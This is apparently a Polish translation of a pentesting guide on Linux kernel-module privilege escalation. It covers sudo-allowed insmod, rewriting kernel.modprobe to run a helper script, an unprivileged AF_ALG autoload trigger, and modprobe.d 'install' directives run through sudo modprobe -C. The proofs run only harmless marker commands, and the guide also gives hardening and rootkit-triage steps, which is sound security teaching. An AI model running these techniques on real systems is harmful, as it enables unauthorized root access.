# <span class="translation-source-anchor" id="kernel-modules-and-modprobe-abuse"></span>Moduły jądra i nadużywanie modprobe

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="kernel-module-and-module-loading-misconfigurations"></span>Błędne konfiguracje modułów jądra i ich ładowania

Obsługa modułów jądra to obszar o dużym wpływie podczas analizy eskalacji uprawnień w systemie Linux. Nie traktuj każdego komunikatu o niepodpisanym module jako samodzielnej oznaki podatności — wykorzystaj go do uzyskania odpowiedzi na praktyczne pytania.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[8]](#references)[[9]](#references)[[10]](#references)</sup>

- Czy bieżący użytkownik może ładować moduły za pomocą `sudo`, uprawnień lub zapisywalnej ścieżki pomocniczej?
- Czy ładowanie modułów jest nadal włączone?
- Czy wymuszanie podpisów modułów jest wyłączone?
- Czy katalogi modułów, pliki modułów lub ścieżki konfiguracji `modprobe.d` są zapisywalne?<sup>[[16]](#references)</sup>
- Czy można odczytać dzienniki jądra, aby potwierdzić, co się wydarzyło?

Wstępna ocena zaczyna się od poniższych kontroli stanu modułów, podpisów, logowania i drzewa modułów.<sup>[[1]](#references)[[2]](#references)[[6]](#references)[[8]](#references)</sup>

```bash
uname -a
uname -r
cat /proc/sys/kernel/modules_disabled 2>/dev/null
grep -Eo '(^| )module\.sig_enforce(=[^ ]*)?' /proc/cmdline 2>/dev/null
grep -E '^(CONFIG_STATIC_USERMODEHELPER|CONFIG_STATIC_USERMODEHELPER_PATH)=' "/boot/config-$(uname -r)" 2>/dev/null
grep -E '^(CONFIG_MODULE_SIG|CONFIG_MODULE_SIG_FORCE)=' "/boot/config-$(uname -r)" 2>/dev/null
cat /proc/sys/kernel/dmesg_restrict 2>/dev/null
dmesg 2>/dev/null | grep -Ei 'module|signature|taint|verification'
find /lib/modules/$(uname -r) -type d -writable -ls 2>/dev/null
find /lib/modules/$(uname -r) -type f -name '*.ko*' -writable -ls 2>/dev/null
```

Interpretation:

- Wartość `modules_disabled=1` oznacza, że nie można ani załadować, ani wyładować modułów, a do ponownego uruchomienia systemu nie da się jej zmienić na `0`.<sup>[[1]](#references)</sup>
- Wartość `module.sig_enforce=1` w wierszu poleceń jądra lub ustawienie `CONFIG_MODULE_SIG_FORCE=y` wymaga prawidłowo podpisanych modułów; w przeciwnym razie mogą zostać załadowane niepodpisane moduły, które oznaczą jądro jako zmodyfikowane.<sup>[[2]](#references)</sup>
- Wartość `dmesg_restrict=0` nie nakłada żadnych ograniczeń na `dmesg`; gdy wynosi `1`, dostęp wymaga uprawnienia `CAP_SYSLOG`.<sup>[[1]](#references)</sup>
- Zapisywalne ścieżki w `/lib/modules/$(uname -r)/` są niebezpieczne, ponieważ podczas ładowania modułów `modprobe` przeszukuje to drzewo i dane zależności.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="loading-a-module-and-reading-kernel-output"></span>Ładowanie modułu i odczytywanie danych wyjściowych jądra

Jeśli masz uzasadnione uprawnienia do załadowania lokalnego modułu, `insmod` wstawia dokładnie wskazany przez Ciebie plik `.ko`. Funkcja inicjalizacyjna modułu uruchamia się podczas jego ładowania, a komunikaty zapisane za pomocą `printk()` trafiają do bufora dziennika jądra, który zwykle odczytuje się poleceniem `dmesg`.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)</sup>

Minimalny tok analizy obejmuje użycie `modinfo` do sprawdzenia metadanych, `insmod` i `rmmod` do załadowania i usunięcia modułu, `lsmod` do potwierdzenia jego załadowania oraz `dmesg` do sprawdzenia dzienników jądra.<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
ls -l ./example.ko
modinfo ./example.ko 2>/dev/null
sudo insmod ./example.ko
lsmod | grep -i example
dmesg | tail -n 30
sudo rmmod example
dmesg | tail -n 30
```

Jeśli `sudo -l` zezwala na użycie `insmod`, `modprobe` lub otoczki tych poleceń, potraktuj to jako krytyczne: `sudo -l` wyświetla uprawnienia użytkownika wywołującego polecenie, a do załadowania modułu jądra wymagane jest uprawnienie `CAP_SYS_MODULE`. Informacje o bezpośrednich ścieżkach opartych na uprawnieniach znajdziesz w sekcji [Uprawnienia w systemie Linux](../interesting-files-permissions/linux-capabilities.md#cap_sys_module).<sup>[[3]](#references)[[9]](#references)[[10]](#references)</sup>

```bash
sudo -l
sudo /sbin/insmod ./example.ko
```

### <span class="translation-source-anchor" id="sudo-allowed-insmod"></span>Polecenie `insmod` dozwolone przez sudo

Reguła sudo zezwalająca użytkownikowi na uruchomienie `insmod` nie jest porównywalna z pozwoleniem na użycie zwykłego narzędzia administracyjnego. Kod inicjalizacyjny modułu uruchamia się podczas jego wstawiania, więc w praktyce należy sprawdzić, czy użytkownik może wybrać lub zmodyfikować ładowany moduł.<sup>[[3]](#references)</sup>

Poniższy ogólny przebieg analizy powtarza kontrole inspekcji, ładowania, stanu, dzienników i usuwania dla badanego modułu.<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
sudo -l
ls -l ./candidate.ko
modinfo ./candidate.ko 2>/dev/null
sudo /sbin/insmod ./candidate.ko
lsmod | grep -i candidate
dmesg | tail -n 30
sudo /sbin/rmmod candidate
```

Jeśli użytkownik może dostarczyć dowolny plik `.ko`, w ramach autoryzowanej oceny należy uznać tę regułę za umożliwiającą pełne przejęcie systemu. Bezpieczniejszym rozwiązaniem operacyjnym jest nieprzydzielanie uprawnień do ładowania modułów przez sudo; jeśli jest to nieuniknione, należy ograniczyć dokładną ścieżkę, właściciela, uprawnienia, zasady podpisywania i procedurę usuwania.<sup>[[3]](#references)[[10]](#references)</sup>

Poniżej pokazano minimalny kod źródłowy i plik Makefile dla nieszkodliwego schematu budowania modułu w kontrolowanym laboratorium; forma `make -C /lib/modules/$(uname -r)/build M=$PWD` jest zgodna z udokumentowanym przez jądro przepływem pracy kbuild dla modułów zewnętrznych.<sup>[[5]](#references)[[7]](#references)</sup>

```c
#include <linux/module.h>
#include <linux/kernel.h>

static int __init demo_init(void) {
    printk(KERN_INFO "demo module loaded\n");
    return 0;
}

static void __exit demo_exit(void) {
    printk(KERN_INFO "demo module unloaded\n");
}

module_init(demo_init);
module_exit(demo_exit);
MODULE_LICENSE("GPL");
```

```makefile
obj-m += demo.o

all:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

Buduj i ładuj moduły wyłącznie w autoryzowanym laboratorium; kbuild buduje moduł zewnętrzny, a polecenia ładowania i usuwania wywołują interfejsy modułów jądra.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[7]](#references)</sup>

```bash
make
sudo insmod demo.ko
dmesg | tail -n 20
sudo rmmod demo
```

### <span class="translation-source-anchor" id="kernelmodprobe--modprobe_path-abuse-checks"></span>Kontrole nadużyć `kernel.modprobe` / `modprobe_path`

`kernel.modprobe` wskazuje pomocniczy program przestrzeni użytkownika, który jądro uruchamia przy żądaniach automatycznego ładowania modułów; ten sysctl wpływa na automatyczne ładowanie, a nie na jawne wstawianie modułów. Jeśli atakujący może zmienić tę wartość na ścieżkę do zapisywalnego pliku wykonywalnego i wywołać żądanie załadowania modułu, ten program pomocniczy staje się ścieżką wykonywania kodu z uprawnieniami. Ustawienie pustego ciągu wyłącza żądania automatycznego ładowania; jeśli `CONFIG_STATIC_USERMODEHELPER=y`, niepusta wartość zostanie zastąpiona ścieżką do statycznego programu pomocniczego wbudowanego podczas kompilacji.<sup>[[1]](#references)</sup>

Sprawdź bieżącą ścieżkę programu pomocniczego za pośrednictwem interfejsu sysctl jądra oraz sprawdź właściciela i uprawnienia docelowego pliku.<sup>[[1]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe 2>/dev/null
sysctl kernel.modprobe 2>/dev/null
ls -l "$(cat /proc/sys/kernel/modprobe 2>/dev/null)" 2>/dev/null
```

Sprawdź, czy można wpływać na sysctl, delegowane reguły sudo lub możliwości pliku.<sup>[[1]](#references)[[9]](#references)[[10]](#references)[[15]](#references)</sup>

```bash
ls -l /proc/sys/kernel/modprobe
sudo -l | grep -E 'sysctl|tee|bash|sh|modprobe'
getcap -r / 2>/dev/null | grep -E 'cap_sys_admin|cap_sys_module'
```

Poniższy schemat przeznaczony wyłącznie do laboratorium zmienia ścieżkę programu pomocniczego i wyzwala udokumentowane żądanie automatycznego ładowania modułu; używaj go tylko w odizolowanym, autoryzowanym systemie.<sup>[[1]](#references)</sup>

We współczesnych jądrach Linuksa nie używaj nieznanego pliku wykonywalnego jako uniwersalnego wyzwalacza: w Linuksie 6.14 usunięto starsze automatyczne ładowanie modułów dla niestandardowych formatów binarnych, natomiast dokumentacja jądra wskazuje nieznany typ systemu plików jako ścieżkę żądania automatycznego załadowania modułu.<sup>[[1]](#references)[[11]](#references)</sup>

```bash
# Example only: requires permission to write kernel.modprobe
printf '#!/bin/sh\nid > /tmp/modprobe-helper-ran\n' > /tmp/helper
chmod +x /tmp/helper
echo /tmp/helper | sudo tee /proc/sys/kernel/modprobe

# Trigger a documented module-autoload request (requires mount privilege)
sudo mount -t definitely-not-a-filesystem none /mnt 2>/dev/null || true
cat /tmp/modprobe-helper-ran 2>/dev/null
```

W systemach z zaostrzonymi zabezpieczeniami operacja powinna się nie powieść, jeśli uprawnienia uniemożliwiają nieuprzywilejowany zapis do `kernel.modprobe`, ścieżka programu pomocniczego nie jest zapisywalna lub automatyczne ładowanie modułów jest wyłączone.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="unprivileged-af_alg-autoload-trigger"></span>Nieuprzywilejowany wyzwalacz automatycznego ładowania przez AF_ALG

Opisany wyżej wyzwalacz systemu plików używa uprzywilejowanego `mount`.<sup>[[1]](#references)</sup> Jeśli dostępne są gniazda AF_ALG, nieuprzywilejowany użytkownik może zamiast tego powiązać gniazdo z celowo nieistniejącym typem.<sup>[[17]](#references)[[18]](#references)</sup> `alg_bind()` żąda następnie `algif-<type>` za pośrednictwem `request_module()`, co wywołuje skonfigurowany program pomocniczy modułów.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> Działa to nadal po usunięciu w Linuksie 6.14 starszego automatycznego ładowania modułów dla nieznanych formatów binarnych i typów plików.<sup>[[11]](#references)[[17]](#references)</sup> Niepowodzenie `bind()` jest oczekiwane, ponieważ dany typ nie istnieje; sprawdź skutek uboczny działania programu pomocniczego, a nie wartość zwrotną gniazda.<sup>[[17]](#references)[[18]](#references)</sup>

W autoryzowanym laboratorium najpierw przygotuj kontrolowany program pomocniczy lub regułę `modprobe.d`, a następnie wywołaj jedno żądanie bez użycia `sudo` ani `CAP_SYS_MODULE`.<sup>[[17]](#references)[[18]](#references)</sup> Python 3.6+ obsługuje krotkę wiązania AF_ALG `(type, name)`.<sup>[[20]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe
cat /proc/sys/crypto/af_alg_restrict 2>/dev/null
python3 - <<'PYCODE'
import socket
with socket.socket(socket.AF_ALG, socket.SOCK_SEQPACKET, 0) as s:
    try:
        s.bind(("htprobe", "unused"))
    except OSError as exc:
        print(f"bind returned: {exc}")
PYCODE
```

Ta ścieżka wymaga dostępnego gniazda AF_ALG i niepustej wartości `kernel.modprobe`.<sup>[[1]](#references)[[18]](#references)</sup> W jądrach z plikiem `/proc/sys/crypto/af_alg_restrict` wartość `2` wyłącza tworzenie gniazd AF_ALG; wartość `1` ogranicza dostępne algorytmy, ale nie blokuje żądania dotyczącego nieistniejącego typu w `alg_bind()`.<sup>[[18]](#references)[[21]](#references)</sup> LSM może odrzucić żądanie załadowania modułu, zanim zostanie wywołany program pomocniczy.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="writable-modprobed-configuration-and-sudo-modprobe--c"></span>Zapisywalna konfiguracja `modprobe.d` i `sudo modprobe -C`

Przed rozwiązaniem nazwy modułu `modprobe` odczytuje pliki `.conf` z katalogów konfiguracyjnych, takich jak `/etc/modprobe.d`, `/run/modprobe.d`, `/usr/local/lib/modprobe.d`, `/usr/lib/modprobe.d` i `/lib/modprobe.d`, w kolejności priorytetów. Plik o tej samej nazwie w katalogu o wyższym priorytecie przesłania plik w katalogu o niższym priorytecie. Co ważniejsze, dyrektywa `install <module> <command>` uruchamia dowolne polecenie powłoki **zamiast** wstawiać ten moduł. Dlatego zapisywalna ścieżka konfiguracji może stać się mechanizmem opóźnionego wykonywania poleceń z uprawnieniami późniejszego uprzywilejowanego procesu `modprobe`; wymuszanie podpisów modułów jądra nie uwierzytelnia tego polecenia przestrzeni użytkownika.<sup>[[16]](#references)</sup>

Skontroluj uprawnienia do katalogów i plików, a następnie przejrzyj efektywną konfigurację. `modprobe -n -v` jest bezpieczne do sprawdzania rozpoznawania modułów, ponieważ tryb próbny ani nie wstawia modułu, ani nie wykonuje polecenia `install`/`remove`. Używaj `modprobe -c` zamiast przestarzałej składni `--showconfig`, którą aktualna dokumentacja kmod oznacza jako przeznaczoną do usunięcia po kmod 36.<sup>[[8]](#references)[[16]](#references)</sup>

```bash
for d in /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d /usr/lib/modprobe.d /lib/modprobe.d; do
    [ -e "$d" ] || continue
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
done

grep -RHE '^[[:space:]]*(install|remove|alias|blacklist)[[:space:]]' \
  /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d \
  /usr/lib/modprobe.d /lib/modprobe.d 2>/dev/null
modprobe -c 2>/dev/null | grep -E '^(install|remove|alias|blacklist)[[:space:]]'
modprobe -n -v <module_name>
```

Nieograniczona reguła sudo dla `modprobe` może zostać wykorzystana do ataku, nawet jeśli dowolne pliki `.ko` nie przechodzą weryfikacji podpisu: `-C` wskazuje katalog konfiguracji kontrolowany przez atakującego, z którego proces uruchomiony przez sudo może wykonać polecenie `install`.<sup>[[8]](#references)[[16]](#references)</sup>

```bash
# Authorized lab proof for an unrestricted `sudo modprobe` rule
D="$(mktemp -d)"
printf '%s\n' 'install ht_probe /bin/sh -c "id > /tmp/ht-modprobe-id"' > "$D/00-ht.conf"
sudo /sbin/modprobe -C "$D" ht_probe
cat /tmp/ht-modprobe-id
```

Jeśli katalog `modprobe.d` widoczny dla pomocnika jądra jest zapisywalny, ten sam [wyzwalacz automatycznego ładowania AF_ALG](#unprivileged-af_alg-autoload-trigger) może natychmiast wykonać dyrektywę `install algif-htprobe`, bez czekania, aż administrator wywoła `modprobe`.<sup>[[16]](#references)[[18]](#references)[[19]](#references)</sup> W autoryzowanym laboratorium umieść nieszkodliwe polecenie zapisujące znacznik w zapisywalnym pliku `.conf`, sprawdź rozpoznawanie za pomocą `modprobe -n -v algif-htprobe`, a następnie uruchom powyższy wyzwalacz.<sup>[[8]](#references)[[16]](#references)</sup> `modules_disabled=1` i wymuszanie podpisywania modułów blokują wstawianie modułów, a nie to polecenie `install` działające w przestrzeni użytkownika; pusty parametr `kernel.modprobe` lub zablokowana ścieżka AF_ALG uniemożliwia jednak tę drogę automatycznego ładowania.<sup>[[1]](#references)[[2]](#references)[[16]](#references)[[18]](#references)[[19]](#references)</sup>

```bash
printf '%s\n' 'install algif-htprobe /bin/sh -c "id > /tmp/ht-modprobe-id"' > /etc/modprobe.d/zz-htprobe.conf
modprobe -n -v algif-htprobe
# Run the AF_ALG trigger above, then inspect /tmp/ht-modprobe-id.
```

Aby ograniczyć ryzyko, nie przyznawaj przez sudo uprawnień do `modprobe` bez ograniczeń argumentów, zadbaj, by wszystkie katalogi konfiguracji należały do roota i nie były zapisywalne, oraz sprawdzaj nieoczekiwane dyrektywy `install`/`remove`. Jeśli zaufany proces administracyjny musi pominąć takie dyrektywy dla jednego modułu, `modprobe --ignore-install` ignoruje je dla wskazanego modułu, ale zależności nadal mogą mieć własne polecenia.<sup>[[8]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="writable-libmodules-review"></span>Przegląd zapisywalnych katalogów `/lib/modules`

Zapisywalne katalogi modułów mogą umożliwiać podmianę modułów, umieszczanie złośliwych modułów lub nadużywanie automatycznego ładowania, zależnie od późniejszego sposobu wywołania `modprobe`; `modprobe` przeszukuje `/lib/modules/$(uname -r)` i korzysta z danych o zależnościach podczas rozpoznawania modułów.<sup>[[8]](#references)</sup>

Sprawdź zapisywalne pliki modułów oraz metadane zależności i aliasów w drzewie modułów aktywnej wersji jądra.<sup>[[8]](#references)</sup>

```bash
KREL="$(uname -r)"
find "/lib/modules/$KREL" -type d -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f -name '*.ko*' -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f \( -name 'modules.dep' -o -name 'modules.alias' -o -name 'modules.order' \) -writable -ls 2>/dev/null
```

Jeśli znajdziesz zapisywalne pliki modułów, sprawdź, jak `modprobe` rozpoznaje zależności i jakie metadane modułu zwraca `modinfo`.<sup>[[8]](#references)[[12]](#references)</sup>

```bash
modprobe --show-depends <module_name> 2>/dev/null
modinfo <module_name> 2>/dev/null
grep -R "<module_name>" /lib/modules/$(uname -r)/modules.* 2>/dev/null
```

Wskazówki dotyczące ochrony:

- Katalog `/lib/modules` powinien należeć do `root:root` i nie powinien być zapisywalny przez użytkowników.<sup>[[8]](#references)</sup>
- Jeśli to możliwe z punktu widzenia działania systemu, ustaw `kernel.modules_disabled=1` po uruchomieniu systemu.<sup>[[1]](#references)</sup>
- Wymuszaj podpisywanie modułów w systemach, które wymagają ładowalnych modułów.<sup>[[2]](#references)</sup>
- Monitoruj zapisy do `/proc/sys/kernel/modprobe`, `/lib/modules` i katalogów konfiguracji `modprobe.d`, a także nieoczekiwane uruchomienia `insmod`/`modprobe`.<sup>[[1]](#references)[[8]](#references)[[16]](#references)</sup>



## <span class="translation-source-anchor" id="module-based-rootkit-triage"></span>Wstępna analiza rootkitów opartych na modułach

Złośliwy moduł może przechwytywać wywołania systemowe, widoki VFS lub `/proc`, ścieżki sieciowe albo kontrole poświadczeń, aby ukrywać procesy i pliki, przekierowywać ruch lub przechwytywać poufne informacje. Może też usunąć się z listy modułów wyświetlanej przez `lsmod`. Mechanizmem utrzymania się w systemie mogą być aliasy lub reguły instalacji w `modprobe.d`, katalog `/etc/modules-load.d`, jednostka systemd, zawartość initramfs albo podmiana prawidłowego pliku `.ko`. Prawidłowy wynik `lsmod` stanowi przydatny dowód, ale naruszenie bezpieczeństwa na poziomie jądra może sprawić, że listy udostępniane przez jądro będą niewiarygodne. Zestaw informacje o załadowanych modułach, plikach na dysku, konfiguracji rozruchu, dziennikach ładowania modułów i zaufanej telemetrii zewnętrznej.

```bash
cat /proc/modules
lsmod
find /lib/modules/"$(uname -r)" -type f -name '*.ko*' -ls 2>/dev/null
grep -R -nE '^(install|softdep|blacklist|options) ' /etc/modprobe.d /run/modprobe.d /usr/lib/modprobe.d 2>/dev/null
find /etc/modules-load.d /usr/lib/modules-load.d -maxdepth 1 -type f -print 2>/dev/null
journalctl -k -b | grep -Ei 'module|taint|signature|lockdown'
cat /proc/sys/kernel/tainted
```

Sprawdź nieoczekiwane nazwy modułów, ścieżki, zależności, sygnatury i czasy ładowania. Komunikaty o skażeniu jądra i niepodpisanych modułach są wskazówkami, a nie dowodem na obecność rootkita. Jeśli podejrzewasz rootkita, zbierz dowody z zaufanego obrazu lub środowiska odzyskiwania, zanim zaczniesz polegać na danych z działającego jądra. Strona [oceny podatności jądra](kernel-vulnerability-assessment.md) omawia konfigurację i narażenie na diagnostykę, w tym tracefs i przypięte obiekty BPF.



## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Dokumentacja /proc/sys/kernel/ — dokumentacja jądra Linux](https://docs.kernel.org/admin-guide/sysctl/kernel.html)
- [2] [Mechanizm podpisywania modułów jądra — dokumentacja jądra Linux](https://www.kernel.org/doc/html/latest/admin-guide/module-signing.html)
- [3] [init_module(2) — strona podręcznika systemu Linux](https://man7.org/linux/man-pages/man2/init_module.2.html)
- [4] [insmod(8) — strona podręcznika systemu Linux](https://man7.org/linux/man-pages/man8/insmod.8.html)
- [5] [Podstawy sterowników — dokumentacja jądra Linux](https://docs.kernel.org/driver-api/basics.html)
- [6] [Rejestrowanie komunikatów za pomocą printk — dokumentacja jądra Linux](https://docs.kernel.org/core-api/printk-basics.html)
- [7] [Budowanie modułów zewnętrznych — dokumentacja jądra Linux](https://docs.kernel.org/kbuild/modules.html)
- [8] [modprobe(8) — strona podręcznika systemu Linux](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [9] [sudo(8) — strona podręcznika systemu Linux](https://man7.org/linux/man-pages/man8/sudo.8.html)
- [10] [capabilities(7) — strona podręcznika systemu Linux](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [11] [Scalenie tagu „execve-v6.14-rc1” — torvalds/linux](https://github.com/torvalds/linux/commit/fadc3ed9ce1cd9ecc5c8be8875f7ec11ab3a7ebe)
- [12] [modinfo(8) — strona podręcznika systemu Linux](https://man7.org/linux/man-pages/man8/modinfo.8.html)
- [13] [lsmod(8) — strona podręcznika systemu Linux](https://man7.org/linux/man-pages/man8/lsmod.8.html)
- [14] [rmmod(8) — strona podręcznika systemu Linux](https://man7.org/linux/man-pages/man8/rmmod.8.html)
- [15] [getcap(8) — strona podręcznika systemu Linux](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [16] [modprobe.d(5) — strona podręcznika systemu Linux](https://man7.org/linux/man-pages/man5/modprobe.d.5.html)
- [17] [Przywracanie techniki modprobe_path: omijanie poprawki search_binary_handler() — Theori](https://theori.io/blog/reviving-the-modprobe-path-technique-overcoming-search-binary-handler-patch)
- [18] [Wiązanie AF_ALG i żądanie modułu — źródła jądra Linux](https://github.com/torvalds/linux/blob/master/crypto/af_alg.c)
- [19] [Wywołanie pomocnika modułu — źródła jądra Linux](https://github.com/torvalds/linux/blob/master/kernel/module/kmod.c)
- [20] [socket — dokumentacja Pythona](https://docs.python.org/3/library/socket.html)
- [21] [/proc/sys/crypto/ — dokumentacja jądra Linuksa](https://docs.kernel.org/admin-guide/sysctl/crypto.html)
{{#include ../../banners/hacktricks-training.md}}
